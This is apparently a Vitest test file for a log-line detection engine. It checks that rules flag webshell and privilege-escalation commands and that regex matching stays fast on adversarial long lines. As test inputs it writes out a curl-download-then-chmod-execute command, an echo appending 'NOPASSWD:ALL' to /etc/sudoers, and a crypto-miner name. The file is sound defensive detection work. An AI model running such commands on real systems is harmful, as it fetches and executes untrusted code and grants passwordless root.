import { describe, expect, it } from "vitest";
import { evaluateLogLine } from "./engine";
import { getLogRule } from "./rules";

const ids = (line: string) => evaluateLogLine(line).matches.map((m) => m.ruleId);

function elapsed(fn: () => void): number {
  const start = performance.now();
  fn();
  return performance.now() - start;
}

describe("log rules on long lines", () => {
  it("still matches the two download/sudoers commands", () => {
    expect(ids("curl -s http://x/a -o /tmp/a && chmod +x /tmp/a")).toContain("webshell_indicator");
    expect(ids("first\ncurl x\ncurl y -o /tmp/a&&chmod +x /tmp/a")).toContain("webshell_indicator");
    expect(ids("echo 'bob ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers")).toContain("privilege_escalation");
    expect(ids("curl -o /tmp/a http://x")).not.toContain("webshell_indicator");
    expect(ids("echo hi >> /tmp/notes")).not.toContain("privilege_escalation");
  });

  it("runs both patterns in bounded time without the cap", () => {
    const lines = [
      "curl ".repeat(400) + "-o /tmp/ ".repeat(400),
      "echo ".repeat(200) + " ".repeat(3_000),
    ];
    const patterns = [getLogRule("webshell_indicator")!.patterns[8], getLogRule("privilege_escalation")!.patterns[3]];
    for (const [i, pattern] of patterns.entries()) {
      expect(elapsed(() => pattern.test(lines[i]))).toBeLessThan(250);
    }
  });

  it("caps the text the rules see", () => {
    const line = "x".repeat(200_000) + " xmrig";
    expect(ids(line)).toEqual([]);
    const adversarial = "curl ".repeat(4_000);
    expect(elapsed(() => void evaluateLogLine(adversarial))).toBeLessThan(1500);
  }, 30_000);
});
